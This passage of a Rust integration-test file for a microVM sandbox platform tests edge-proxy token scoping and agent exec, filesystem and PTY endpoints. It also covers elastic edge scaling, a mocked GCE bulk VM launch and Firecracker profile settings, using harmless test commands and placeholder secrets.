    let temp_dir = std::env::temp_dir().join(format!("mabox-o14-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&temp_dir);
    std::fs::create_dir_all(&temp_dir).expect("create o14 dir");
    let vsock_path = temp_dir.join("vsock.sock");
    let _ = std::fs::remove_file(&vsock_path);

    struct Wave9Resolver {
        routes: LockFreeMap<String, SandboxRouteInfo>,
        edges: LockFreeMap<String, String>,
    }

    impl EdgeRouteResolver for Wave9Resolver {
        fn lookup_route<'a>(
            &'a self,
            sandbox_id: &'a str,
        ) -> Pin<Box<dyn Future<Output = Result<Option<SandboxRouteInfo>, String>> + Send + 'a>>
        {
            let res = self.routes.pin().get(sandbox_id).cloned();
            Box::pin(async move { Ok(res) })
        }

        fn trigger_resume<'a>(
            &'a self,
            _route: &'a SandboxRouteInfo,
        ) -> Pin<Box<dyn Future<Output = Result<(), String>> + Send + 'a>> {
            Box::pin(async { Ok(()) })
        }

        fn register_edge<'a>(
            &'a self,
            report: &'a EdgeHeartbeatReport,
        ) -> Pin<Box<dyn Future<Output = Result<(), String>> + Send + 'a>> {
            self.edges
                .pin()
                .insert(report.edge_id.clone(), report.tunnel_addr.clone());
            Box::pin(async { Ok(()) })
        }

        fn deregister_edge<'a>(
            &'a self,
            edge_id: &'a str,
            _registration_token: Option<&'a str>,
        ) -> Pin<Box<dyn Future<Output = Result<(), String>> + Send + 'a>> {
            self.edges.pin().remove(edge_id);
            Box::pin(async { Ok(()) })
        }
    }

    async fn send_http_raw(addr: std::net::SocketAddr, raw: &str) -> String {
        let mut sock = TokioTcpStream::connect(addr).await.expect("connect edge");
        sock.write_all(raw.as_bytes()).await.expect("write req");
        sock.flush().await.expect("flush req");
        let mut out = Vec::new();
        sock.read_to_end(&mut out).await.expect("read resp");
        String::from_utf8_lossy(&out).into_owned()
    }

    async fn post_json(
        addr: std::net::SocketAddr,
        path: &str,
        extra_headers: &str,
        body: &str,
    ) -> (u16, String, String) {
        let req = format!(
            "POST {path} HTTP/1.1\r\nHost: edge.mabox.local\r\nContent-Type: application/json\r\nContent-Length: {}\r\n{extra_headers}Connection: close\r\n\r\n{body}",
            body.len()
        );
        let raw = send_http_raw(addr, &req).await;
        let (head, resp_body) = raw.split_once("\r\n\r\n").unwrap_or((&raw, ""));
        let status = head
            .lines()
            .next()
            .and_then(|l| l.split_whitespace().nth(1))
            .and_then(|c| c.parse::<u16>().ok())
            .unwrap_or(0);
        (status, head.to_owned(), resp_body.to_owned())
    }

    fn decode_chunked_str(raw: &str) -> String {
        let mut out = String::new();
        let mut rest = raw;
        while let Some((len_line, after_len)) = rest.split_once("\r\n") {
            let len = usize::from_str_radix(len_line.trim(), 16).unwrap_or(0);
            if len == 0 {
                break;
            }
            if after_len.len() < len {
                break;
            }
            out.push_str(&after_len[..len]);
            rest = after_len[len..].strip_prefix("\r\n").unwrap_or("");
        }
        out
    }

    rt.block_on(async {
        // ---------------------------------------------------------------------
        // 1) Real Firecracker-style vsock UDS serving BOTH `CONNECT 1024`
        //    (real `GuestAgent::serve_stream`) AND `CONNECT 1026` (preview HTTP)
        // ---------------------------------------------------------------------
        let uds_listener = TokioUnixListener::bind(&vsock_path).expect("bind vsock uds");
        let vsock_task = tokio::spawn(async move {
            loop {
                let Ok((stream, _)) = uds_listener.accept().await else {
                    break;
                };
                tokio::spawn(async move {
                    let mut reader = BufReader::new(stream);
                    let mut line = String::new();
                    if reader.read_line(&mut line).await.is_err() {
                        return;
                    }
                    let mut stream = reader.into_inner();
                    if line.trim() == "CONNECT 1024" {
                        if stream.write_all(b"OK 1024\n").await.is_err()
                            || stream.flush().await.is_err()
                        {
                            return;
                        }
                        if let Ok(std_stream) = stream.into_std() {
                            let _ = std_stream.set_nonblocking(false);
                            if let Ok(mut writer) = std_stream.try_clone() {
                                std::thread::spawn(move || {
                                    let _ = GuestAgent::default()
                                        .serve_stream(std_stream, &mut writer);
                                });
                            }
                        }
                    } else if line.trim() == "CONNECT 1026" {
                        if stream.write_all(b"OK 1026\n").await.is_err()
                            || stream.flush().await.is_err()
                        {
                            return;
                        }
                        let mut port_buf = [0_u8; 2];
                        if stream.read_exact(&mut port_buf).await.is_err() {
                            return;
                        }
                        let mut req_buf = [0_u8; 2048];
                        let _ = stream.read(&mut req_buf).await;
                        let _ = stream
                            .write_all(
                                b"HTTP/1.1 200 OK\r\nContent-Length: 10\r\nConnection: close\r\n\r\npreview-ok",
                            )
                            .await;
                    }
                });
            }
        });

        let signing_secret = "wave9-oracle14-hmac-secret";
        let api_token = "wave9-control-api-bearer";
        let resolver = Arc::new(Wave9Resolver {
            routes: LockFreeMap::new(),
            edges: LockFreeMap::new(),
        });
        resolver.routes.pin().insert(
            "sb-w9".to_owned(),
            SandboxRouteInfo {
                tenant: "t-w9".to_owned(),
                sandbox: "sb-w9".to_owned(),
                pool: "gcp-us".to_owned(),
                desired: None,
                observed: "running".to_owned(),
                assigned_node: Some("worker-w9-1".to_owned()),
                revision: 2,
                runtime_generation: 1,
                fence_token: 1,
                connection_parking: mabox_proxy::ConnectionParkingConfig::default(),
            },
        );

        // Bind Edge-A with self-registration enabled (dynamic discovery).
        let edge_a = EdgeProxyHandle::bind(
            "127.0.0.1:0".parse().unwrap(),
            "127.0.0.1:0".parse().unwrap(),
            EdgeProxyConfig {
                pool: "gcp-us".to_owned(),
                preview_domain: "mabox.dev".to_owned(),
                preview_signing_secret: Some(signing_secret.to_owned()),
                control_api_token: Some(api_token.to_owned()),
                node_registration_token: Some("tunnel-sec-w9".to_owned()),
                registration: Some(EdgeRegistrationConfig {
                    edge_id: "edge-a".to_owned(),
                    advertise_tunnel_addr: String::new(), // populated below via explicit check
                    advertise_public_addr: String::new(),
                    heartbeat_interval: Duration::from_secs(10),
                }),
                ..EdgeProxyConfig::default()
            },
            Arc::clone(&resolver) as Arc<dyn EdgeRouteResolver>,
        )
        .await
        .expect("bind edge-a");
        resolver
            .edges
            .pin()
            .insert("edge-a".to_owned(), edge_a.tunnel_addr().to_string());

        let worker_reg = Arc::new(WorkerIngressRegistry::new());
        worker_reg.register(
            "sb-w9".to_owned(),
            SandboxIngressTarget::firecracker_vsock(vsock_path.clone()),
        );
        // Worker starts with ZERO static edge addresses and reconciles dynamically!
        let mut worker_pool = WorkerTunnelPoolHandle::spawn(
            Vec::new(),
            "worker-w9-1".to_owned(),
            "gcp-us".to_owned(),
            "tunnel-sec-w9".to_owned(),
            Duration::from_millis(40),
            Arc::clone(&worker_reg),
        )
        .expect("spawn dynamic worker pool");
        let discovered_1: Vec<String> = resolver.edges.pin().values().cloned().collect();
        worker_pool.reconcile_endpoints(discovered_1);

        let wait_deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        while edge_a.tunnel_registry().get("worker-w9-1").is_none() {
            assert!(tokio::time::Instant::now() < wait_deadline);
            tokio::time::sleep(Duration::from_millis(15)).await;
        }

        // ---------------------------------------------------------------------
        // 2) Ironclad Security Isolation: Preview Cookie/Query/Token REJECTED on /_mabox/agent/*
        //    and Agent Token REJECTED on preview subdomains!
        // ---------------------------------------------------------------------
        let exp = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs()
            + 300;
        let preview_tok = sign_preview_token(
            signing_secret,
            &PreviewTokenClaims::preview("t-w9", "sb-w9", 3000, "gcp-us", exp),
        )
        .expect("sign preview");
        let agent_tok = sign_preview_token(
            signing_secret,
            &PreviewTokenClaims::agent("t-w9", "sb-w9", "gcp-us", exp),
        )
        .expect("sign agent");

        let exec_body = r#"{"program":"/bin/echo","args":["wave9-direct"]}"#;
        // 2a. Valid preview cookie MUST be rejected with 401 on agent route!
        let (st_cookie, _, _) = post_json(
            edge_a.public_addr(),
            "/_mabox/agent/sb-w9/exec",
            &format!("Cookie: mabox_preview={preview_tok}\r\n"),
            exec_body,
        )
        .await;
        assert_eq!(st_cookie, 401, "preview cookie must never authorize agent exec");

        // 2b. Valid preview query param MUST be rejected with 401 on agent route!
        let (st_query, _, _) = post_json(
            edge_a.public_addr(),
            &format!("/_mabox/agent/sb-w9/exec?mabox_token={preview_tok}"),
            "",
            exec_body,
        )
        .await;
        assert_eq!(st_query, 401, "preview query token must never authorize agent exec");

        // 2c. Valid preview Bearer token (scope="preview") MUST be rejected with 403!
        let (st_preview_bearer, _, _) = post_json(
            edge_a.public_addr(),
            "/_mabox/agent/sb-w9/exec",
            &format!("Authorization: Bearer {preview_tok}\r\n"),
            exec_body,
        )
        .await;
        assert_eq!(
            st_preview_bearer, 403,
            "scope=preview bearer must be rejected on /_mabox/agent/*"
        );

        // 2d. Valid agent Bearer token (scope="agent") MUST be rejected with 403 on preview subdomain!
        let preview_with_agent = send_http_raw(
            edge_a.public_addr(),
            &format!(
                "GET / HTTP/1.1\r\nHost: 3000-sb-w9.gcp-us.mabox.dev\r\nAuthorization: Bearer {agent_tok}\r\nConnection: close\r\n\r\n"
            ),
        )
        .await;
        assert!(
            preview_with_agent.starts_with("HTTP/1.1 403"),
            "scope=agent token must be rejected on preview subdomain: {preview_with_agent}"
        );

        // ---------------------------------------------------------------------
        // 3) Zero-DB Direct Edge `exec`, chunked NDJSON `exec/stream`, and native `fs/*`
        // ---------------------------------------------------------------------
        let (st_exec, head_exec, body_exec) = post_json(
            edge_a.public_addr(),
            "/_mabox/agent/sb-w9/exec",
            &format!("Authorization: Bearer {agent_tok}\r\n"),
            exec_body,
        )
        .await;
        assert_eq!(st_exec, 200, "exec failed: {head_exec}\n{body_exec}");
        assert!(head_exec.contains("X-Mabox-Data-Plane: edge-direct"));
        let exec_json: serde_json::Value = serde_json::from_str(&body_exec).expect("exec json");
        assert_eq!(exec_json["exit_code"], 0);
        assert_eq!(exec_json["stdout_text"], "wave9-direct\n");

        // Streaming chunked NDJSON `/_mabox/agent/sb-w9/exec/stream` with API bearer token.
        let stream_body =
            r#"{"program":"/bin/sh","args":["-c","printf 'chunk-1\\n'; printf 'chunk-2\\n'"]}"#;
        let (st_stream, head_stream, raw_stream) = post_json(
            edge_a.public_addr(),
            "/_mabox/agent/sb-w9/exec/stream",
            &format!("Authorization: Bearer {api_token}\r\n"),
            stream_body,
        )
        .await;
        assert_eq!(st_stream, 200);
        assert!(head_stream.contains("application/x-ndjson"));
        let decoded_ndjson = decode_chunked_str(&raw_stream);
        let events: Vec<serde_json::Value> = decoded_ndjson
            .lines()
            .filter(|l| !l.trim().is_empty())
            .map(|l| serde_json::from_str(l).expect("ndjson event"))
            .collect();
        assert_eq!(events.first().expect("first")["kind"], "accepted");
        assert_eq!(events.last().expect("last")["kind"], "finished");
        assert_eq!(events.last().expect("last")["exit_code"], 0);
        let mut streamed_bytes = Vec::new();
        for ev in &events {
            if ev["kind"] == "stdout"
                && let Some(arr) = ev["data"].as_array()
            {
                for v in arr {
                    streamed_bytes.push(u8::try_from(v.as_u64().unwrap_or(0)).unwrap_or(0));
                }
            }
        }
        assert_eq!(
            String::from_utf8_lossy(&streamed_bytes),
            "chunk-1\nchunk-2\n"
        );

        // Native `fs/write`, `fs/stat`, `fs/read`, `fs/list` directly through vsock:1024!
        let test_file = temp_dir.join("nested").join("wave9.txt");
        let test_file_str = test_file.to_string_lossy().into_owned();
        let nested_dir_str = temp_dir.join("nested").to_string_lossy().into_owned();
        let (st_w, _, body_w) = post_json(
            edge_a.public_addr(),
            "/_mabox/agent/sb-w9/fs/write",
            &format!("Authorization: Bearer {agent_tok}\r\n"),
            &serde_json::json!({
                "path": test_file_str,
                "content": "hello-zero-db-fs",
                "create_parents": true,
                "mode": 0o640
            })
            .to_string(),
        )
        .await;
        assert_eq!(st_w, 200, "fs/write failed: {body_w}");
        assert_eq!(
            serde_json::from_str::<serde_json::Value>(&body_w).unwrap()["bytes"],
            16
        );

        let (st_stat, _, body_stat) = post_json(
            edge_a.public_addr(),
            "/_mabox/agent/sb-w9/fs/stat",
            &format!("Authorization: Bearer {agent_tok}\r\n"),
            &serde_json::json!({ "path": test_file_str }).to_string(),
        )
        .await;
        assert_eq!(st_stat, 200);
        let stat_json: serde_json::Value = serde_json::from_str(&body_stat).unwrap();
        assert_eq!(stat_json["exists"], true);
        assert_eq!(stat_json["size_bytes"], 16);

        let (st_r, _, body_r) = post_json(
            edge_a.public_addr(),
            "/_mabox/agent/sb-w9/fs/read",
            &format!("Authorization: Bearer {agent_tok}\r\n"),
            &serde_json::json!({ "path": test_file_str }).to_string(),
        )
        .await;
        assert_eq!(st_r, 200);
        assert_eq!(
            serde_json::from_str::<serde_json::Value>(&body_r).unwrap()["text"],
            "hello-zero-db-fs"
        );

        let (st_l, _, body_l) = post_json(
            edge_a.public_addr(),
            "/_mabox/agent/sb-w9/fs/list",
            &format!("Authorization: Bearer {agent_tok}\r\n"),
            &serde_json::json!({ "path": nested_dir_str }).to_string(),
        )
        .await;
        assert_eq!(st_l, 200);
        assert_eq!(
            serde_json::from_str::<serde_json::Value>(&body_l).unwrap()["entries"][0]["name"],
            "wave9.txt"
        );

        // ---------------------------------------------------------------------
        // 4) Real RFC 6455 WebSocket Interactive PTY (`GET /_mabox/agent/sb-w9/pty`)
        // ---------------------------------------------------------------------
        let mut pty_sock = TokioTcpStream::connect(edge_a.public_addr())
            .await
            .expect("connect pty ws");
        let ws_key = "dGhlIHNhbXBsZSBub25jZQ==";
        let pty_req = format!(
            "GET /_mabox/agent/sb-w9/pty?program=%2Fbin%2Fsh&mode=text HTTP/1.1\r\nHost: edge.mabox.local\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: {ws_key}\r\nSec-WebSocket-Version: 13\r\nAuthorization: Bearer {agent_tok}\r\n\r\n"
        );
        pty_sock.write_all(pty_req.as_bytes()).await.expect("write pty");
        let mut resp_head = Vec::new();
        let mut b = [0_u8; 1];
        while !resp_head.ends_with(b"\r\n\r\n") {
            pty_sock.read_exact(&mut b).await.expect("read ws head");
            resp_head.push(b[0]);
        }
        let resp_head_str = String::from_utf8_lossy(&resp_head);
        assert!(resp_head_str.starts_with("HTTP/1.1 101"), "got: {resp_head_str}");
        assert!(
            resp_head_str.contains(&format!("Sec-WebSocket-Accept: {}", compute_ws_accept(ws_key)))
        );

        // Send masked RFC 6455 text frame into live guest `/bin/sh` stdin!
        let cmd_bytes = b"printf 'pty-live-ok\\n'; exit 0\n";
        let mask = [0xAA_u8, 0xBB, 0xCC, 0xDD];
        let mut masked_frame = vec![0x81_u8, 0x80 | u8::try_from(cmd_bytes.len()).unwrap()];
        masked_frame.extend_from_slice(&mask);
        for (i, byte) in cmd_bytes.iter().enumerate() {
            masked_frame.push(*byte ^ mask[i & 3]);
        }
        pty_sock.write_all(&masked_frame).await.expect("write ws cmd");
        pty_sock.flush().await.expect("flush ws cmd");

        // Read unmasked server WS frames until Close frame (opcode 0x8) arrives!
        let mut pty_stdout = Vec::new();
        let mut close_reason = String::new();
        loop {
            let mut hdr = [0_u8; 2];
            pty_sock.read_exact(&mut hdr).await.expect("read ws frame hdr");
            let opcode = hdr[0] & 0x0F;
            let len_code = hdr[1] & 0x7F;
            let len: usize = match len_code {
                0..=125 => usize::from(len_code),
                126 => {
                    let mut ext = [0_u8; 2];
                    pty_sock.read_exact(&mut ext).await.expect("ext16");
                    usize::from(u16::from_be_bytes(ext))
                }
                _ => panic!("unexpected 64-bit ws frame in test"),
            };
            let mut payload = vec![0_u8; len];
            if len > 0 {
                pty_sock.read_exact(&mut payload).await.expect("ws payload");
            }
            if opcode == 0x1 || opcode == 0x2 {
                pty_stdout.extend_from_slice(&payload);
            } else if opcode == 0x8 {
                if payload.len() >= 2 {
                    close_reason = String::from_utf8_lossy(&payload[2..]).into_owned();
                }
                break;
            }
        }
        assert!(
            String::from_utf8_lossy(&pty_stdout).contains("pty-live-ok\n"),
            "unexpected pty output: {}",
            String::from_utf8_lossy(&pty_stdout)
        );
        assert_eq!(close_reason, "exit:0");
        assert_eq!(edge_a.stats().agent_pty_total, 1);
        assert_eq!(edge_a.stats().agent_exec_total, 2);
        assert_eq!(edge_a.stats().agent_fs_total, 4);

        // ---------------------------------------------------------------------
        // 5) Dynamic `1 -> 2 -> 1` Elastic Edge Scaling (Zero Worker Restart!)
        // ---------------------------------------------------------------------
        let edge_b = EdgeProxyHandle::bind(
            "127.0.0.1:0".parse().unwrap(),
            "127.0.0.1:0".parse().unwrap(),
            EdgeProxyConfig {
                pool: "gcp-us".to_owned(),
                preview_domain: "mabox.dev".to_owned(),
                preview_signing_secret: Some(signing_secret.to_owned()),
                control_api_token: Some(api_token.to_owned()),
                node_registration_token: Some("tunnel-sec-w9".to_owned()),
                ..EdgeProxyConfig::default()
            },
            Arc::clone(&resolver) as Arc<dyn EdgeRouteResolver>,
        )
        .await
        .expect("bind edge-b");
        resolver
            .edges
            .pin()
            .insert("edge-b".to_owned(), edge_b.tunnel_addr().to_string());

        // Scale out 1 -> 2: worker dynamically opens tunnel to Edge-B without touching Edge-A!
        let discovered_2: Vec<String> = resolver.edges.pin().values().cloned().collect();
        worker_pool.reconcile_endpoints(discovered_2);
        let b_deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        while edge_b.tunnel_registry().get("worker-w9-1").is_none() {
            assert!(tokio::time::Instant::now() < b_deadline);
            tokio::time::sleep(Duration::from_millis(15)).await;
        }

        // Scale in 2 -> 1: Edge-A shuts down & deregisters; Edge-B serves seamlessly!
        edge_a.shutdown();
        resolver.edges.pin().remove("edge-a");
        let discovered_after: Vec<String> = resolver.edges.pin().values().cloned().collect();
        worker_pool.reconcile_endpoints(discovered_after);
        let (st_b, _, body_b) = post_json(
            edge_b.public_addr(),
            "/_mabox/agent/sb-w9/exec",
            &format!("Authorization: Bearer {agent_tok}\r\n"),
            exec_body,
        )
        .await;
        assert_eq!(st_b, 200, "Edge-B exec after Edge-A scale-in failed: {body_b}");
        assert_eq!(
            serde_json::from_str::<serde_json::Value>(&body_b).unwrap()["stdout_text"],
            "wave9-direct\n"
        );

        // ---------------------------------------------------------------------
        // 6) Concurrent GCE `bulkInsert` Batch Scaling (6 Burst VMs in 1 Call + Zone Fallback)
        // ---------------------------------------------------------------------
        let mock_gce_listener = std::net::TcpListener::bind("127.0.0.1:0").expect("bind gce mock");
        let mock_gce_addr = mock_gce_listener.local_addr().expect("gce mock addr");
        let gce_calls = Arc::new(AtomicUsize::new(0));
        let gce_calls_clone = Arc::clone(&gce_calls);
        let mock_gce_thread = std::thread::spawn(move || {
            for _ in 0..2 {
                let (mut sock, _) = mock_gce_listener.accept().expect("accept gce");
                let mut raw = Vec::new();
                let mut buf = [0_u8; 4096];
                let hdr_end = loop {
                    let n = sock.read(&mut buf).expect("read gce");
                    raw.extend_from_slice(&buf[..n]);
                    if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                        break pos;
                    }
                };
                let head = String::from_utf8_lossy(&raw[..hdr_end]);
                let cl = head
                    .lines()
                    .find_map(|l| {
                        let (k, v) = l.split_once(':')?;
                        k.eq_ignore_ascii_case("content-length")
                            .then(|| v.trim().parse::<usize>().ok())
                            .flatten()
                    })
                    .unwrap_or(0);
                while raw.len() < hdr_end + 4 + cl {
                    let n = sock.read(&mut buf).expect("read gce body");
                    raw.extend_from_slice(&buf[..n]);
                }
                let seq = gce_calls_clone.fetch_add(1, Ordering::SeqCst);
                if seq == 0 {
                    let msg = r#"{"error":{"code":503,"message":"ZONE_RESOURCE_POOL_EXHAUSTED"}}"#;
                    let resp = format!(
                        "HTTP/1.1 503 Service Unavailable\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{msg}",
                        msg.len()
                    );
                    sock.write_all(resp.as_bytes()).expect("write 503");
                } else {
                    let msg = r#"{"name":"op-o14-bulk","status":"RUNNING"}"#;
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{msg}",
                        msg.len()
                    );
                    sock.write_all(resp.as_bytes()).expect("write 200");
                }
            }
        });

        let gce_driver = GceWorkerDriver::new(GceWorkerConfig {
            project: "mabox-oracle14".to_owned(),
            zone: "us-central1-a".to_owned(),
            fallback_zones: vec!["us-central1-b".to_owned()],
            machine_type: "n4-highcpu-8".to_owned(),
            spot: true,
            use_bulk_insert: true,
            no_external_ip: true,
            compute_api_base: Some(format!("http://{mock_gce_addr}")),
            access_token: Some("ya29.oracle14".to_owned()),
            ..GceWorkerConfig::default()
        })
        .expect("gce driver");
        let batch: Vec<(String, ScaleUpRole)> = (0..6)
            .map(|i| (format!("mabox-w-burst-o14-{i}"), ScaleUpRole::Burst))
            .collect();
        let created_vms = gce_driver
            .create_instances_batch_dyn(&batch)
            .expect("bulkInsert 6 VMs");
        assert_eq!(created_vms.len(), 6);
        assert!(created_vms.iter().all(|vm| vm.zone == "us-central1-b"));
        assert_eq!(gce_calls.load(Ordering::SeqCst), 2);
        mock_gce_thread.join().expect("mock gce join");

        worker_pool.shutdown();
        edge_b.shutdown();
        vsock_task.abort();
    });

    let _ = std::fs::remove_dir_all(&temp_dir);
}

#[test]
#[allow(clippy::too_many_lines)]
fn oracle_15_ci_runner_vmm_knobs_and_agent_zero_regression() {
    use mabox_control::{MountKind, MountSpec, MountWriteMode};

    let root = unique_temp_dir("oracle15-ci-runner");
    let fake_fc = write_fake_firecracker(&root);
    let kernel = root.join("vmlinux-ci");
    let rootfs = root.join("rootfs.ext4");
    fs::write(&kernel, b"fake-ci-kernel").expect("write kernel");
    fs::write(&rootfs, b"fake-ci-rootfs").expect("write rootfs");

    let catalog = ProfileCatalog::from_json_overlay(
        r#"[{
            "name": "ci-bare-metal",
            "description": "Bare-metal CI runner with 2M hugepages, SMT, and NVMe rate limits",
            "default_vcpu_count": 8,
            "default_memory_mib": 16384,
            "max_vcpu_count": 32,
            "max_memory_mib": 65536,
            "track_dirty_pages": false,
            "evict_on_pause": true,
            "prefer_uffd": true,
            "smt": true,
            "drive_io_engine": "async",
            "rootfs_cache_type": "unsafe",
            "huge_pages": "2m",
            "disk_bandwidth_mib_s": 500,
            "disk_iops_limit": 25000
        }]"#,
    )
    .expect("valid ci-bare-metal overlay");

    let mut config = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, root.join("state"));
    config.uffd_lazy_memory = false;
    config.profiles = catalog;
    let mut runtime = FirecrackerRuntime::new(config);

    // Pre-populate two local ext4 shadow images so `prepare_firecracker_mounts`
    // clones them via CoW without needing host `mke2fs`.
    let shadow_dir = root.join("shadow-images");
    fs::create_dir_all(&shadow_dir).expect("create shadow images dir");
    let cache_img = shadow_dir.join("repo-cache.ext4");
    let rw_img = shadow_dir.join("writable-scratch.ext4");
    fs::write(&cache_img, b"fake-cow-cache-ext4").expect("write cache img");
    fs::write(&rw_img, b"fake-rw-ext4").expect("write rw img");

    let ci_spec = SandboxSpec {
        image_ref: rootfs.display().to_string(),
        vcpu_count: 8,
        memory_mib: 16_384,
        hard_ttl: Some(Duration::from_secs(3600)),
        lease_ttl: None,
        renewal_window: Duration::from_secs(30),
    };

    // Case 1: Built-in `ci-runner` mounts an ephemeral shadow drive (`Unsafe`)
    // alongside a non-ephemeral ReadWrite shadow drive (MUST stay `Writeback`!),
    // disables dirty-page tracking, enables `io_engine = Async`, and trims virtio-balloon.
    let ci_id = SandboxId::new("ci-job-1").expect("valid id");
    let ci_dir = root.join("state/sandboxes/ci-job-1");
    let (srv, rx) = spawn_mock_fc_server(
        ci_dir.join("firecracker.sock"),
        ci_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    let ci_policy = SandboxPolicy {
        profile: Some("ci-runner".to_owned()),
        mounts: vec![
            MountSpec {
                name: "cargo-cache".to_owned(),
                source: cache_img.display().to_string(),
                mount_path: "/cache/cargo".to_owned(),
                read_only: false,
                kind: MountKind::Shadow,
                write_mode: MountWriteMode::Ephemeral,
                ..MountSpec::default()
            },
            MountSpec {
                name: "rw-state".to_owned(),
                source: rw_img.display().to_string(),
                mount_path: "/var/lib/durable".to_owned(),
                read_only: false,
                kind: MountKind::Shadow,
                write_mode: MountWriteMode::ReadWrite,
                ..MountSpec::default()
            },
        ],
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&ci_id, &ci_spec, &ci_policy)
        .expect("launch ci-runner");
    srv.join().expect("ci-runner mock fc exit");
    let ci_reqs: HashMap<String, serde_json::Value> =
        rx.recv().expect("ci-runner requests").into_iter().collect();

    let rootfs_req = &ci_reqs["PUT /drives/rootfs HTTP/1.1"];
    assert_eq!(rootfs_req["io_engine"], "Async");
    assert_eq!(rootfs_req["cache_type"], "Unsafe");

    let ephemeral_shadow_req = &ci_reqs["PUT /drives/shadow_0 HTTP/1.1"];
    assert_eq!(ephemeral_shadow_req["is_read_only"], true);
    assert_eq!(ephemeral_shadow_req["io_engine"], "Async");
    assert_eq!(
        ephemeral_shadow_req["cache_type"], "Unsafe",
        "ephemeral shadow drive should use Unsafe cache on ci-runner"
    );

    let rw_shadow_req = &ci_reqs["PUT /drives/shadow_1 HTTP/1.1"];
    assert_eq!(rw_shadow_req["is_read_only"], false);
    assert_eq!(rw_shadow_req["io_engine"], "Async");
    assert_eq!(
        rw_shadow_req["cache_type"], "Writeback",
        "non-ephemeral ReadWrite drive must NEVER use Unsafe cache even on ci-runner"
    );

    let ci_mc = &ci_reqs["PUT /machine-config HTTP/1.1"];
    assert_eq!(ci_mc["track_dirty_pages"], false);
    assert_eq!(ci_mc["smt"], false);
    assert!(ci_mc.get("huge_pages").is_none());
    assert!(
        !ci_reqs.contains_key("PUT /balloon HTTP/1.1"),
        "ci-runner must omit virtio-balloon"
    );
    runtime.destroy(&ci_id).expect("destroy ci-job-1");

    // Case 2: Bare-metal CI overlay emits `huge_pages: "2M"`, `smt: true`, and
    // disk `rate_limiter` token buckets.
    let bm_id = SandboxId::new("ci-bm-1").expect("valid id");
    let bm_dir = root.join("state/sandboxes/ci-bm-1");
    let (srv2, rx2) = spawn_mock_fc_server(
        bm_dir.join("firecracker.sock"),
        bm_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    let bm_policy = SandboxPolicy {
        profile: Some("ci-bare-metal".to_owned()),
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&bm_id, &ci_spec, &bm_policy)
        .expect("launch ci-bare-metal");
    srv2.join().expect("ci-bare-metal mock fc exit");
    let bm_reqs: HashMap<String, serde_json::Value> = rx2
        .recv()
        .expect("ci-bare-metal requests")
        .into_iter()
        .collect();

    let bm_drive = &bm_reqs["PUT /drives/rootfs HTTP/1.1"];
    assert_eq!(bm_drive["io_engine"], "Async");
    assert_eq!(bm_drive["cache_type"], "Unsafe");
    assert_eq!(
        bm_drive["rate_limiter"]["bandwidth"]["size"],
        500 * 1024 * 1024
    );
    assert_eq!(bm_drive["rate_limiter"]["ops"]["size"], 25_000);

    let bm_mc = &bm_reqs["PUT /machine-config HTTP/1.1"];
    assert_eq!(bm_mc["smt"], true);
    assert_eq!(bm_mc["huge_pages"], "2M");
    assert_eq!(bm_mc["track_dirty_pages"], false);
    runtime.destroy(&bm_id).expect("destroy ci-bm-1");

    // Case 3: Zero-regression check — `coding-agent` profile emits NONE of the
    // CI-only fields and retains dirty-page tracking + virtio-balloon.
    let agent_id = SandboxId::new("agent-zero-reg").expect("valid id");
    let agent_dir = root.join("state/sandboxes/agent-zero-reg");
    let (srv3, rx3) = spawn_mock_fc_server(
        agent_dir.join("firecracker.sock"),
        agent_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    let agent_spec = SandboxSpec {
        image_ref: rootfs.display().to_string(),
        vcpu_count: 2,
        memory_mib: 2048,
        hard_ttl: None,
        lease_ttl: None,
        renewal_window: Duration::from_secs(30),
    };
    let agent_policy = SandboxPolicy {
        profile: Some("coding-agent".to_owned()),
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&agent_id, &agent_spec, &agent_policy)
        .expect("launch coding-agent");
    srv3.join().expect("coding-agent mock fc exit");
    let agent_reqs: HashMap<String, serde_json::Value> = rx3
        .recv()
        .expect("coding-agent requests")
        .into_iter()
        .collect();

    let agent_drive = &agent_reqs["PUT /drives/rootfs HTTP/1.1"];
    assert!(agent_drive.get("io_engine").is_none());
    assert!(agent_drive.get("cache_type").is_none());
    assert!(agent_drive.get("rate_limiter").is_none());

    let agent_mc = &agent_reqs["PUT /machine-config HTTP/1.1"];
    assert_eq!(agent_mc["track_dirty_pages"], true);
    assert_eq!(agent_mc["smt"], false);
    assert!(agent_mc.get("huge_pages").is_none());
    assert!(
        agent_reqs.contains_key("PUT /balloon HTTP/1.1"),
        "coding-agent must keep virtio-balloon intact"
    );
    runtime.destroy(&agent_id).expect("destroy agent-zero-reg");

    let _ = fs::remove_dir_all(&root);
}

#[test]
#[allow(clippy::too_many_lines)]
fn oracle_16_physical_core_pinning() {
    use mabox_node::HostCpuTopology;

    let root = unique_temp_dir("oracle16-pin-phys");
    let fake_fc = write_fake_firecracker(&root);
    let kernel = root.join("vmlinux-c4");
    let rootfs = root.join("rootfs.ext4");
    fs::write(&kernel, b"fake-c4-kernel").expect("write kernel");
    fs::write(&rootfs, b"fake-c4-rootfs").expect("write rootfs");

    let catalog = ProfileCatalog::from_json_overlay(
        r#"[{
            "name": "ci-c4-phys",
            "description": "GCP c4-lssd tpc=1 pinned CI runner",
            "default_vcpu_count": 4,
            "default_memory_mib": 8192,
            "max_vcpu_count": 32,
            "max_memory_mib": 65536,
            "track_dirty_pages": false,
            "evict_on_pause": true,
            "prefer_uffd": false,
            "drive_io_engine": "async",
            "rootfs_cache_type": "unsafe",
            "huge_pages": "2m",
            "pin_physical_cores": true
        }]"#,
    )
    .expect("valid ci-c4-phys overlay");

    // Synthetic 8 physical core / 16 logical thread host matching GCP c4-standard-16-lssd.
    let mut entries = Vec::new();
    for core in 0..8_u32 {
